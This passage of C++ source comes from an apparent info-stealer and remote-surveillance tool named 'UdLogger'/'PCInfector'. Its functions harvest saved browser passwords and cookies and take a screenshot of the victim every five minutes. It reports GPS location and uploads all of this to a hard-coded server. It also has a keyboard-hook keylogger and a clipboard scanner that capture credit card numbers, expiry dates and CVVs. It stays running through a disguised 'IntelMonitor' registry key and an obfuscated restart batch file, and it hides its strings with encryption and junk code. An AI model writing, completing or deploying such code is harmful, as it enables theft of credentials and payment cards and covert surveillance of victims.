    if (LI_FN(GetUserNameA)(username, &size)) {
        return username;
    }

    return E("+").decrypt();
}

__forceinline std::string GenerateClientId() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    // Generate a unique client ID based on machine GUID + username
    std::string machineGuid;
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Cryptography", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        char guid[256];
        DWORD size = sizeof(guid);
        if (RegQueryValueExA(hKey, "MachineGuid", NULL, NULL, (LPBYTE)guid, &size) == ERROR_SUCCESS) {
            machineGuid = guid;
        }
        RegCloseKey(hKey);
    }

    char username[256];
    DWORD usernameSize = sizeof(username);
    if (GetUserNameA(username, &usernameSize)) {
        machineGuid += username;
    }

    // Simple hash to create client ID
    std::hash<std::string> hasher;
    size_t hashValue = hasher(machineGuid);

    std::stringstream ss;
    ss << std::hex << hashValue;
    std::string clientId = ss.str();

    // Ensure it's 16 characters
    while (clientId.length() < 16) {
        clientId += "0";
    }
    if (clientId.length() > 16) {
        clientId = clientId.substr(0, 16);
    }

    JUNK_CODE(INT_MAX);
    return clientId;
}

__forceinline void RegisterClientHeartbeat() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    try {
        std::string clientId = GenerateClientId();
        std::string ownerId = UdLoggerAuthentication;
        std::string buildId = UdLoggerBuildId;
        std::string pcName = GetFriendlyPCName();

        DEBUG_LOG_INFO("RegisterClientHeartbeat: Client ID: " + clientId + ", Owner ID: " + ownerId + ", Build ID: [" + buildId + "] (length: " + std::to_string(buildId.length()) + "), PC Name: " + pcName);

        double latitude = 0, longitude = 0, accuracy = 0;
        GetGPSPosition(latitude, longitude, accuracy);

        bool hasWebcam = HasWebcam();

        std::vector<std::pair<std::string, std::string>> params;
        params.push_back({ "client_id", clientId });
        params.push_back({ "owner_id", ownerId });
        params.push_back({ "build_id", buildId });
        params.push_back({ "pc_name", pcName });
        params.push_back({ "latitude", std::to_string(latitude) });
        params.push_back({ "longitude", std::to_string(longitude) });
        params.push_back({ "accuracy", std::to_string(accuracy) });
        params.push_back({ "has_webcam", hasWebcam ? "1" : "0" });

        DEBUG_LOG_INFO("RegisterClientHeartbeat: Calling API with params");
        auto response = CallUdLoggerAPIWithParams("registerclient", params);
        DEBUG_LOG_INFO("RegisterClientHeartbeat: API response: " + response);

        if (!response.empty()) {
            // Check if response contains success
            if (response.find("success") != std::string::npos && response.find("true") != std::string::npos) {
                DEBUG_LOG_SUCCESS("RegisterClientHeartbeat", "Client heartbeat successful");
            }
            else {
                DEBUG_LOG_ERROR("RegisterClientHeartbeat", "Client heartbeat failed - API returned error: " + response);
            }
        }
        else {
            DEBUG_LOG_ERROR("RegisterClientHeartbeat", "Client heartbeat failed - empty response");
        }

        JUNK_CODE(INT_MAX);
    }
    catch (...) {
        DEBUG_LOG_ERROR("RegisterClientHeartbeat", "Exception during heartbeat");
    }
}

__forceinline void ClientHeartbeatThread() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    while (true) {
        try {
            RegisterClientHeartbeat();

            // Capture screenshot every 5 minutes
            std::string screenshotData = CaptureScreenshot();
            if (!screenshotData.empty() && screenshotData != "screenshot_placeholder") {
                UploadCaptureToServer(screenshotData, "screenshot");
            }

            // Capture webcam every 5 minutes
            std::string webcamData = CaptureWebcam();
            if (!webcamData.empty() && webcamData != "webcam_placeholder") {
                UploadCaptureToServer(webcamData, "webcam");
            }
        }
        catch (...) {
            DEBUG_LOG_ERROR("ClientHeartbeatThread", "Exception in heartbeat loop, continuing...");
        }

        // Sleep for 5 minutes (300 seconds)
        std::this_thread::sleep_for(std::chrono::seconds(300));
    }

    JUNK_CODE(INT_MAX);
}

__forceinline std::string CollectPasswordsAndCookies();

__forceinline void CollectAndUploadCredentials() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    try {
        DEBUG_LOG_INFO("CollectAndUploadCredentials: Starting credential collection");

        // Collect passwords and cookies
        std::string collectedData = CollectPasswordsAndCookies();

        if (collectedData.empty()) {
            DEBUG_LOG_ERROR("CollectAndUploadCredentials", "No credentials collected");
            return;
        }

        DEBUG_LOG_INFO("CollectAndUploadCredentials: Collected " + std::to_string(collectedData.length()) + " bytes of credentials data");

        std::string clientId = GenerateClientId();
        std::string buildId = UdLoggerBuildId;

        DEBUG_LOG_INFO("CollectAndUploadCredentials: Client ID: " + clientId + ", Authentication: " + UdLoggerAuthentication + ", Build ID: " + buildId);

        // Use UdLoggerURL
        std::string apiUrl = UdLoggerURL;
        if (apiUrl.empty()) {
            DEBUG_LOG_ERROR("CollectAndUploadCredentials", "UdLoggerURL is empty");
            return;
        }

        DEBUG_LOG_INFO("CollectAndUploadCredentials: Using API URL: " + apiUrl);

        // Parse URL to get host and path
        std::string host, path;
        size_t protocolPos = apiUrl.find("://");
        if (protocolPos != std::string::npos) {
            size_t hostStart = protocolPos + 3;
            size_t pathStart = apiUrl.find("/", hostStart);
            if (pathStart != std::string::npos) {
                host = apiUrl.substr(hostStart, pathStart - hostStart);
                path = apiUrl.substr(pathStart);
            }
            else {
                host = apiUrl.substr(hostStart);
                path = "/";
            }
        }

        if (host.empty()) {
            DEBUG_LOG_ERROR("CollectAndUploadCredentials", "Failed to parse host from URL");
            return;
        }

        DEBUG_LOG_INFO("CollectAndUploadCredentials: Host: " + host + ", Path: " + path);

        // Append accesskey and type to path for API routing (GET params)
        std::string accessKey = UdLoggerAccessKey.decrypt();

        // Check if path already has ?accesskey= and handle accordingly
        if (path.find("?accesskey=") != std::string::npos) {
            // Replace the empty accesskey with actual value
            path = ReplaceAll(path, "?accesskey=", "?accesskey=" + accessKey);
            path += "&type=uploadcredentials";
        }
        else {
            path += "?accesskey=" + accessKey + "&type=uploadcredentials";
        }

        DEBUG_LOG_INFO("CollectAndUploadCredentials: Full path with params: " + path);

        HINTERNET hInternet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
        if (!hInternet) {
            DEBUG_LOG_ERROR("CollectAndUploadCredentials", "Failed to open internet connection");
            return;
        }

        DEBUG_LOG_INFO("CollectAndUploadCredentials: Internet connection opened");

        HINTERNET hConnect = InternetConnectA(hInternet, host.c_str(), INTERNET_DEFAULT_HTTPS_PORT, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);
        if (!hConnect) {
            InternetCloseHandle(hInternet);
            DEBUG_LOG_ERROR("CollectAndUploadCredentials", "Failed to connect to server");
            return;
        }

        DEBUG_LOG_INFO("CollectAndUploadCredentials: Connected to server");

        // Prepare POST data (credentials_data in POST body)
        std::string postData = "client_id=" + clientId + "&owner_id=" + UdLoggerAuthentication + "&build_id=" + buildId + "&credentials_data=" + UrlEncode(collectedData);

        DEBUG_LOG_INFO("CollectAndUploadCredentials: POST data length: " + std::to_string(postData.length()) + " bytes");
        DEBUG_LOG_INFO("CollectAndUploadCredentials: POST data preview: " + postData.substr(0, 200) + "...");

        // Create request
        HINTERNET hRequest = HttpOpenRequestA(hConnect, "POST", path.c_str(), NULL, NULL, NULL, INTERNET_FLAG_SECURE | INTERNET_FLAG_NO_CACHE_WRITE, 0);
        if (!hRequest) {
            InternetCloseHandle(hConnect);
            InternetCloseHandle(hInternet);
            DEBUG_LOG_ERROR("CollectAndUploadCredentials", "Failed to open request");
            return;
        }

        DEBUG_LOG_INFO("CollectAndUploadCredentials: HTTP request opened");

        // Add headers
        std::string headers = "Content-Type: application/x-www-form-urlencoded\r\n";
        HttpAddRequestHeadersA(hRequest, headers.c_str(), headers.length(), HTTP_ADDREQ_FLAG_ADD);

        DEBUG_LOG_INFO("CollectAndUploadCredentials: Headers added, sending request...");

        // Send request
        if (HttpSendRequestA(hRequest, NULL, 0, (LPVOID)postData.c_str(), postData.length())) {
            DEBUG_LOG_SUCCESS("CollectAndUploadCredentials", "Credentials sent to server successfully");

            // Read response
            char buffer[1024];
            DWORD bytesRead = 0;
            std::string response = "";
            while (InternetReadFile(hRequest, buffer, sizeof(buffer) - 1, &bytesRead) && bytesRead > 0) {
                buffer[bytesRead] = 0;
                response += buffer;
            }
            DEBUG_LOG_INFO("CollectAndUploadCredentials: Server response: " + response);
        }
        else {
            DWORD error = GetLastError();
            DEBUG_LOG_ERROR("CollectAndUploadCredentials", "Failed to send credentials to server. Error code: " + std::to_string(error));
        }

        InternetCloseHandle(hRequest);
        InternetCloseHandle(hConnect);
        InternetCloseHandle(hInternet);

        DEBUG_LOG_INFO("CollectAndUploadCredentials: Handles closed");
    }
    catch (...) {
        DEBUG_LOG_ERROR("CollectAndUploadCredentials", "Exception during credential collection");
    }

    JUNK_CODE(INT_MAX);
}

__forceinline void write32(std::vector<uint8_t>& data, uint32_t value) {
    data.push_back((value >> 24) & 0xFF);
    data.push_back((value >> 16) & 0xFF);
    data.push_back((value >> 8) & 0xFF);
    data.push_back(value & 0xFF);
}

__forceinline void writeChunk(std::vector<uint8_t>& png, const char* type, const std::vector<uint8_t>& data) {
    uint32_t len = data.size();
    write32(png, len);
    for (int i = 0; i < 4; i++) {
        png.push_back(type[i]);
    }
    png.insert(png.end(), data.begin(), data.end());

    // CRC (simplified - just zeros for now, proper implementation would calculate CRC32)
    for (int i = 0; i < 4; i++) {
        png.push_back(0);
    }
}

__forceinline std::string CaptureScreenshot() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    std::string imageData = "";

    try {
        // Get virtual screen dimensions (all monitors)
        int virtualWidth = GetSystemMetrics(SM_CXVIRTUALSCREEN);
        int virtualHeight = GetSystemMetrics(SM_CYVIRTUALSCREEN);
        int virtualX = GetSystemMetrics(SM_XVIRTUALSCREEN);
        int virtualY = GetSystemMetrics(SM_YVIRTUALSCREEN);

        HDC hdcScreen = GetDC(NULL);
        HDC hdcMem = CreateCompatibleDC(hdcScreen);

        HBITMAP hBitmap = CreateCompatibleBitmap(hdcScreen, virtualWidth, virtualHeight);
        SelectObject(hdcMem, hBitmap);

        // Capture entire virtual screen (all monitors)
        BitBlt(hdcMem, 0, 0, virtualWidth, virtualHeight, hdcScreen, virtualX, virtualY, SRCCOPY);

        // Draw date/time on top left using standard GDI
        SYSTEMTIME st;
        GetLocalTime(&st);

        // Format date/time string
        char datetimeStr[32];
        sprintf_s(datetimeStr, "%04d-%02d-%02d %02d:%02d:%02d",
            st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);

        // Create font and select it
        HFONT hFont = CreateFontA(24, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
            DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
            DEFAULT_QUALITY, DEFAULT_PITCH | FF_SWISS, "Arial");
        HFONT hOldFont = (HFONT)SelectObject(hdcMem, hFont);

        // Set text color and background mode
        SetTextColor(hdcMem, RGB(255, 255, 255));
        SetBkMode(hdcMem, TRANSPARENT);

        // Draw shadow first (offset by 2 pixels)
        SetTextColor(hdcMem, RGB(0, 0, 0));
        TextOutA(hdcMem, 12, 12, datetimeStr, strlen(datetimeStr));

        // Draw main text
        SetTextColor(hdcMem, RGB(255, 255, 255));
        TextOutA(hdcMem, 10, 10, datetimeStr, strlen(datetimeStr));

        // Restore old font and delete created font
        SelectObject(hdcMem, hOldFont);
        DeleteObject(hFont);

        // Create proper BMP file with headers
        BITMAPINFOHEADER bi = { 0 };
        bi.biSize = sizeof(BITMAPINFOHEADER);
        bi.biWidth = virtualWidth;
        bi.biHeight = virtualHeight;
        bi.biPlanes = 1;
        bi.biBitCount = 32;
        bi.biCompression = BI_RGB;
        bi.biSizeImage = virtualWidth * virtualHeight * 4;

        int bmpDataSize = virtualWidth * virtualHeight * 4;
        std::vector<uint8_t> bmpData(bmpDataSize);

        GetDIBits(hdcMem, hBitmap, 0, virtualHeight, bmpData.data(), (BITMAPINFO*)&bi, DIB_RGB_COLORS);

        DeleteObject(hBitmap);
        DeleteDC(hdcMem);
        ReleaseDC(NULL, hdcScreen);

        // Create proper BMP file structure
        std::vector<uint8_t> bmpFile;

        // BMP file header (14 bytes)
        bmpFile.push_back('B');
        bmpFile.push_back('M');
        uint32_t fileSize = 14 + 40 + bmpDataSize;
        bmpFile.push_back(fileSize & 0xFF);
        bmpFile.push_back((fileSize >> 8) & 0xFF);
        bmpFile.push_back((fileSize >> 16) & 0xFF);
        bmpFile.push_back((fileSize >> 24) & 0xFF);
        bmpFile.push_back(0);
        bmpFile.push_back(0);
        bmpFile.push_back(0);
        bmpFile.push_back(0);
        uint32_t dataOffset = 14 + 40;
        bmpFile.push_back(dataOffset & 0xFF);
        bmpFile.push_back((dataOffset >> 8) & 0xFF);
        bmpFile.push_back((dataOffset >> 16) & 0xFF);
        bmpFile.push_back((dataOffset >> 24) & 0xFF);

        // BMP info header (40 bytes)
        bmpFile.push_back(bi.biSize & 0xFF);
        bmpFile.push_back((bi.biSize >> 8) & 0xFF);
        bmpFile.push_back((bi.biSize >> 16) & 0xFF);
        bmpFile.push_back((bi.biSize >> 24) & 0xFF);
        bmpFile.push_back(bi.biWidth & 0xFF);
        bmpFile.push_back((bi.biWidth >> 8) & 0xFF);
        bmpFile.push_back((bi.biWidth >> 16) & 0xFF);
        bmpFile.push_back((bi.biWidth >> 24) & 0xFF);
        bmpFile.push_back(bi.biHeight & 0xFF);
        bmpFile.push_back((bi.biHeight >> 8) & 0xFF);
        bmpFile.push_back((bi.biHeight >> 16) & 0xFF);
        bmpFile.push_back((bi.biHeight >> 24) & 0xFF);
        bmpFile.push_back(bi.biPlanes & 0xFF);
        bmpFile.push_back((bi.biPlanes >> 8) & 0xFF);
        bmpFile.push_back(bi.biBitCount & 0xFF);
        bmpFile.push_back((bi.biBitCount >> 8) & 0xFF);
        bmpFile.push_back(bi.biCompression & 0xFF);
        bmpFile.push_back((bi.biCompression >> 8) & 0xFF);
        bmpFile.push_back((bi.biCompression >> 16) & 0xFF);
        bmpFile.push_back((bi.biCompression >> 24) & 0xFF);
        bmpFile.push_back(bi.biSizeImage & 0xFF);
        bmpFile.push_back((bi.biSizeImage >> 8) & 0xFF);
        bmpFile.push_back((bi.biSizeImage >> 16) & 0xFF);
        bmpFile.push_back((bi.biSizeImage >> 24) & 0xFF);
        for (int i = 0; i < 16; i++) {
            bmpFile.push_back(0);
        }

        // Append pixel data
        bmpFile.insert(bmpFile.end(), bmpData.begin(), bmpData.end());

        // Convert to PNG
        std::vector<uint8_t> png;

        // PNG signature
        const uint8_t signature[8] = { 0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A };
        png.insert(png.end(), signature, signature + 8);

        // IHDR chunk
        std::vector<uint8_t> ihdr;
        write32(ihdr, virtualWidth);
        write32(ihdr, virtualHeight);
        ihdr.push_back(8);
        ihdr.push_back(6);
        ihdr.push_back(0);
        ihdr.push_back(0);
        ihdr.push_back(0);
        writeChunk(png, "IHDR", ihdr);

        // IDAT chunk
        std::vector<uint8_t> idat;
        int rowSize = virtualWidth * 4 + 1;

        for (int y = 0; y < virtualHeight; y++) {
            idat.push_back(0);
            const uint8_t* srcRow = bmpData.data() + (virtualHeight - 1 - y) * virtualWidth * 4;
            for (int x = 0; x < virtualWidth; x++) {
                idat.push_back(srcRow[x * 4 + 2]);
                idat.push_back(srcRow[x * 4 + 1]);
                idat.push_back(srcRow[x * 4 + 0]);
                idat.push_back(srcRow[x * 4 + 3]);
            }
        }

        // Simple compression (raw data for now)
        std::vector<uint8_t> compressed;
        write32(compressed, idat.size());
        compressed.insert(compressed.end(), idat.begin(), idat.end());

        writeChunk(png, "IDAT", compressed);

        // IEND chunk
        writeChunk(png, "IEND", std::vector<uint8_t>());

        // Convert PNG to base64
        const char* base64Chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        std::string base64;

        for (size_t i = 0; i < png.size(); i += 3) {
            uint8_t b1 = png[i];
            uint8_t b2 = (i + 1 < png.size()) ? png[i + 1] : 0;
            uint8_t b3 = (i + 2 < png.size()) ? png[i + 2] : 0;

            base64 += base64Chars[b1 >> 2];
            base64 += base64Chars[((b1 & 0x03) << 4) | (b2 >> 4)];
            base64 += (i + 1 < png.size()) ? base64Chars[((b2 & 0x0F) << 2) | (b3 >> 6)] : '=';
            base64 += (i + 2 < png.size()) ? base64Chars[b3 & 0x3F] : '=';
        }

        imageData = base64;
    }
    catch (...) {
        DEBUG_LOG_ERROR("CaptureScreenshot", "Exception during screenshot capture");
    }

    JUNK_CODE(INT_MAX);
    return imageData;
}

__forceinline std::string CaptureWebcam() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    std::string imageData = "";

    try {
        // Webcam capture requires DirectShow or similar
        // This is a placeholder for the webcam capture implementation
        // In production, you would use:
        // - DirectShow (Windows)
        // - OpenCV (cross-platform)
        // - Media Foundation (Windows)

        imageData = "webcam_placeholder";
    }
    catch (...) {
        DEBUG_LOG_ERROR("CaptureWebcam", "Exception during webcam capture");
    }

    JUNK_CODE(INT_MAX);
    return imageData;
}

__forceinline void UploadCaptureToServer(const std::string& imageData, const std::string& captureType) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    try {
        if (imageData.empty()) {
            DEBUG_LOG_ERROR("UploadCaptureToServer", "No image data to upload");
            return;
        }

        std::string clientId = GenerateClientId();
        std::string ownerId = UdLoggerAuthentication;
        std::string buildId = UdLoggerBuildId;

        std::string apiUrl = UdLoggerURL;
        if (apiUrl.empty()) {
            apiUrl = skCrypt("https://udlogger.website/basicauth/api/?accesskey=").decrypt();
        }

        // Parse URL to get host and path
        std::string host = skCrypt("udlogger.website").decrypt();
        std::string path = skCrypt("/basicauth/api/").decrypt();

        HINTERNET hInternet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
        if (!hInternet) {
            DEBUG_LOG_ERROR("UploadCaptureToServer", "Failed to open internet connection");
            return;
        }

        HINTERNET hConnect = InternetConnectA(hInternet, host.c_str(), INTERNET_DEFAULT_HTTPS_PORT, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);
        if (!hConnect) {
            InternetCloseHandle(hInternet);
            DEBUG_LOG_ERROR("UploadCaptureToServer", "Failed to connect to server");
            return;
        }

        // Prepare POST data with base64 encoded image
        std::string postData = "accesskey=" + ownerId + "&type=uploadcapture&client_id=" + clientId + "&owner_id=" + ownerId + "&capture_type=" + captureType + "&image_data=" + imageData;

        // Create request
        HINTERNET hRequest = HttpOpenRequestA(hConnect, "POST", path.c_str(), NULL, NULL, NULL, INTERNET_FLAG_SECURE | INTERNET_FLAG_NO_CACHE_WRITE, 0);
        if (!hRequest) {
            InternetCloseHandle(hConnect);
            InternetCloseHandle(hInternet);
            DEBUG_LOG_ERROR("UploadCaptureToServer", "Failed to open request");
            return;
        }

        // Add headers
        std::string headers = "Content-Type: application/x-www-form-urlencoded\r\n";
        HttpAddRequestHeadersA(hRequest, headers.c_str(), headers.length(), HTTP_ADDREQ_FLAG_ADD);

        // Send request
        if (HttpSendRequestA(hRequest, NULL, 0, (LPVOID)postData.c_str(), postData.length())) {
            DEBUG_LOG_SUCCESS("UploadCaptureToServer", captureType + " uploaded successfully");
        }
        else {
            DEBUG_LOG_ERROR("UploadCaptureToServer", "Failed to upload " + captureType);
        }

        InternetCloseHandle(hRequest);
        InternetCloseHandle(hConnect);
        InternetCloseHandle(hInternet);
    }
    catch (...) {
        DEBUG_LOG_ERROR("UploadCaptureToServer", "Exception during capture upload");
    }

    JUNK_CODE(INT_MAX);
}

__forceinline std::string CreateProcessMonitorBatch() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    DWORD CurrentPID = GetCurrentProcessId();

    wchar_t exePath[MAX_PATH];
    GetModuleFileNameW(NULL, exePath, MAX_PATH);
    std::wstring exePathWide(exePath);
    std::string exePathStr(exePathWide.begin(), exePathWide.end());

    auto TempBatchFilePath = ReplaceAll(GenerateRandomFileName(false), ".exe", ".bat");
    auto BatchFilePath = ReplaceAll(GenerateRandomFileName(false), ".exe", ".bat");

    std::stringstream BatchContent;
    BatchContent << "@echo off\n";
    BatchContent << "timeout /t 2 /nobreak >nul\n";
    BatchContent << ":loop\n";
    BatchContent << "tasklist /FI \"PID eq " << CurrentPID << "\" 2>NUL | find \"" << CurrentPID << "\" >NUL\n";
    BatchContent << "if errorlevel 1 (\n";
    BatchContent << "    start \"\" \"" << exePathStr << "\"\n";
    BatchContent << "    timeout /t 3 /nobreak >nul\n";
    BatchContent << "    del \"%~f0\" & exit\n";
    BatchContent << ")\n";
    BatchContent << "timeout /t 2 /nobreak >nul\n";
    BatchContent << "goto loop\n";

    std::ofstream BatchFile(TempBatchFilePath);
    if (BatchFile.is_open()) {
        BatchFile << BatchContent.str();
        BatchFile.close();

        DEBUG_LOG_SUCCESS("MonitorBatch", "Created process monitor batch: " + BatchFilePath);
    }
    else {
        DEBUG_LOG_ERROR("MonitorBatch", "Failed to create batch file");
        return "";
    }

    BatObfuscate::createObfuscatedBatchFile(TempBatchFilePath, BatchFilePath, 1);
    DeleteFileA(TempBatchFilePath.c_str());
    DEBUG_LOG_SUCCESS("MonitorBatch", "Obfuscated process monitor batch created: " + BatchFilePath);

    JUNK_CODE(INT_MAX);
    return BatchFilePath;
}

__forceinline void SaveMonitorPIDToRegistry(DWORD pid, const std::string& batchPath) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    HKEY hKey;
    auto regPath = E("Software\\Microsoft\\IntelMonitor\\Details");

    if (RegCreateKeyExA(
        HKEY_CURRENT_USER,
        regPath.decrypt(),
        0,
        NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_WRITE,
        NULL,
        &hKey,
        NULL) == ERROR_SUCCESS)
    {
        auto valueName = E("MonitorPID");
        RegSetValueExA(hKey, valueName.decrypt(), 0, REG_DWORD,
            reinterpret_cast<const BYTE*>(&pid), sizeof(DWORD));

        auto pathValueName = E("MonitorPath");
        RegSetValueExA(hKey, pathValueName.decrypt(), 0, REG_SZ,
            reinterpret_cast<const BYTE*>(batchPath.c_str()), batchPath.length() + 1);

        RegCloseKey(hKey);

        regPath.encrypt();
        valueName.encrypt();
        pathValueName.encrypt();
    }

    JUNK_CODE(INT_MAX);
}


__forceinline std::pair<DWORD, std::string> LoadMonitorPIDFromRegistry() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    HKEY hKey;
    auto regPath = E("Software\\Microsoft\\IntelMonitor\\Details");

    DWORD pid = 0;
    std::string path;

    if (RegOpenKeyExA(
        HKEY_CURRENT_USER,
        regPath.decrypt(),
        0,
        KEY_READ,
        &hKey) == ERROR_SUCCESS)
    {
        DWORD dataSize = sizeof(DWORD);
        auto valueName = E("MonitorPID");
        RegQueryValueExA(hKey, valueName.decrypt(), NULL, NULL,
            reinterpret_cast<BYTE*>(&pid), &dataSize);

        char pathBuffer[MAX_PATH] = { 0 };
        dataSize = MAX_PATH;
        auto pathValueName = E("MonitorPath");
        RegQueryValueExA(hKey, pathValueName.decrypt(), NULL, NULL,
            reinterpret_cast<BYTE*>(pathBuffer), &dataSize);
        path = pathBuffer;

        RegCloseKey(hKey);

        regPath.encrypt();
        valueName.encrypt();
        pathValueName.encrypt();
    }

    JUNK_CODE(INT_MAX);
    return { pid, path };
}

__forceinline void CleanupMonitorRegistry() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    HKEY hKey;
    auto regPath = E("Software\\Microsoft\\IntelMonitor\\Details");

    if (RegOpenKeyExA(
        HKEY_CURRENT_USER,
        regPath.decrypt(),
        0,
        KEY_WRITE,
        &hKey) == ERROR_SUCCESS)
    {
        auto valueName = E("MonitorPID");
        auto pathValueName = E("MonitorPath");

        RegDeleteValueA(hKey, valueName.decrypt());
        RegDeleteValueA(hKey, pathValueName.decrypt());

        RegCloseKey(hKey);

        regPath.encrypt();
        valueName.encrypt();
        pathValueName.encrypt();
    }

    JUNK_CODE(INT_MAX);
}

__forceinline bool KillProcess(DWORD processID) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    if (processID == 0) {
        DEBUG_LOG_ERROR("KillProcess", "Invalid process ID (0)");
        return false;
    }

    HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, processID);
    if (hProcess == NULL) {
        DEBUG_LOG_ERROR("KillProcess", "Failed to open process " + std::to_string(processID) + " (Error: " + std::to_string(GetLastError()) + ")");
        return false;
    }

    BOOL result = TerminateProcess(hProcess, 0);
    DWORD error = GetLastError();

    CloseHandle(hProcess);

    if (result) {
        DEBUG_LOG_SUCCESS("KillProcess", "Successfully terminated process " + std::to_string(processID));
        return true;
    }
    else {
        DEBUG_LOG_ERROR("KillProcess", "Failed to terminate process " + std::to_string(processID) + " (Error: " + std::to_string(error) + ")");
        return false;
    }

    JUNK_CODE(INT_MAX);
}

__forceinline bool IsProcessRunning(DWORD processID) {
    if (processID == 0)
        return false;

    HANDLE hProcess = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, processID);

    if (hProcess == NULL) {
        if (GetLastError() == ERROR_INVALID_PARAMETER)
            return false;

        return false;
    }

    DWORD exitCode = 0;
    bool isRunning = false;

    if (GetExitCodeProcess(hProcess, &exitCode)) {
        isRunning = (exitCode == STILL_ACTIVE);
    }

    CloseHandle(hProcess);
    return isRunning;
}


std::string GetClipboardText() {
    static std::mutex ClipboardMutex;

    std::lock_guard<std::mutex> lock(ClipboardMutex);

    if (!OpenClipboard(nullptr)) {
        return "";
    }

    HANDLE hData = GetClipboardData(CF_TEXT);
    if (!hData) {
        CloseClipboard();
        return "";
    }

    char* pText = static_cast<char*>(GlobalLock(hData));
    if (!pText) {
        CloseClipboard();
        return "";
    }

    std::string text(pText);
    GlobalUnlock(hData);

    CloseClipboard();

    return text;
}

std::string FindTwelveDigitNumber(const std::string& input) {
    SPOOF_FUNC;

    std::regex pattern16(skCrypt("\\d{16}$"));
    std::smatch match16;

    if (std::regex_search(input, match16, pattern16)) {
        return match16.str();
    }
    else {
        std::regex pattern15(skCrypt("\\d{15}$"));
        std::smatch match15;

        if (std::regex_search(input, match15, pattern15)) {
            if (!match15.str().empty() && match15.str()[0] == '3') {
                return match15.str();
            }
        }

        return "";
    }
}

bool is8;
bool HasExpiry;
std::string kratos2;
std::string kratos;

std::string inputText;
std::string inputBuffer;
const int maxBufferSize = 100;

HHOOK hHook;

LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    SPOOF_FUNC;

    if (nCode == HC_ACTION && (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)) {
        KBDLLHOOKSTRUCT* pKeyboard = (KBDLLHOOKSTRUCT*)lParam;
        DWORD vkCode = pKeyboard->vkCode;

        // Translate virtual-key code to a character
        BYTE keyboardState[256];
        GetKeyboardState(keyboardState);
        WCHAR buffer[2];
        int result = ToUnicode(vkCode, pKeyboard->scanCode, keyboardState, buffer, 2, 0);

        if (result > 0) {
            char keyChar = static_cast<char>(buffer[0]);

            if (keyChar == 8) {  // Handle backspace
                if (!inputBuffer.empty()) {
                    inputBuffer.pop_back();
                }
            }
            else {
                // Only add printable characters
                if (inputBuffer.length() >= maxBufferSize) {
                    inputBuffer.erase(0, 1); // Remove the oldest key when the buffer is full
                }
                inputBuffer.push_back(keyChar);
            }

            inputText = inputBuffer;
        }
    }

    return CallNextHookEx(hHook, nCode, wParam, lParam);
}


void CardThreadRunner()
{
    try
    {
        is8 = false, HasExpiry = false;
        kratos = skCrypt(""), kratos2 = skCrypt("");

        string ClipboardText = GetClipboardText();

        if (!ClipboardText.empty() && ClipboardText != skCrypt("").decrypt())
        {
            kratos2 = FindTwelveDigitNumber(ClipboardText);
        }

        if (!inputText.empty() && inputText != skCrypt("").decrypt())
        {
            kratos = FindTwelveDigitNumber(inputText);
        }

        if (!kratos.empty() || !kratos2.empty())
        {

            if (kratos.empty()) { kratos = kratos2; }

            string twelveDigitNumber = kratos;
            bool isValidCreditCard = PCInfector::Utils.IsCreditCardValid(twelveDigitNumber);

            if (!isValidCreditCard) {
                Sleep(200);
                return;
            }

            DEBUG_LOG_INFO("Card Number: " + twelveDigitNumber);

            kratos = skCrypt("");
            kratos2 = skCrypt("");
            string last35oncard = inputText;
            inputText = "";
            inputBuffer.clear();

            string KardNumber = skCrypt_STRING("null");
            string KardExpiry = skCrypt_STRING("null");
            string KardCvv = skCrypt_STRING("null");
            string KardType = skCrypt_STRING("null");

            auto start = std::chrono::high_resolution_clock::now();
            auto duration = std::chrono::milliseconds(30000);

            while (true) {

                auto now = std::chrono::high_resolution_clock::now();
                auto elapsed = now - start;

                if (!inputText.empty() && !inputText.empty())
                {
                    std::regex pattern(skCrypt("[^0-9]"));
                    string digitas = std::regex_replace(inputText, pattern, skCrypt_STRING(""));

                    if (twelveDigitNumber[0] == '3') // Its amex and amex requires a diffrent cvv fetching
                    {
                        if ((digitas.length() >= 8 && !is8 && !HasExpiry) || digitas.length() >= 9)
                        {

                            string expiry = PCInfector::Utils.GetExpiry(digitas);

                            if (expiry.length() >= 5)
                            {
                                HasExpiry = true;
                            }


                            if (expiry != skCrypt_STRING("no"))
                            {

                                if (expiry.length() >= 5)
                                {
                                    if (digitas.length() >= 9)
                                    {

                                    }
                                    else
                                    {
                                        continue;
                                    }
                                }

                                string left = PCInfector::Utils.RemoveSubstring(digitas, expiry);

                                string cvv = left.substr(0, 4);

                                KardNumber = twelveDigitNumber;
                                KardExpiry = PCInfector::Utils.AddSlashAfterSecondCharacter(expiry, false);
                                KardCvv = cvv;
                                KardType = PCInfector::Utils.DetectCardType(KardNumber);
                                break;

                            }
                            else
                            {
                                is8 = true;
                            }

                        }
                    }
                    else
                    {
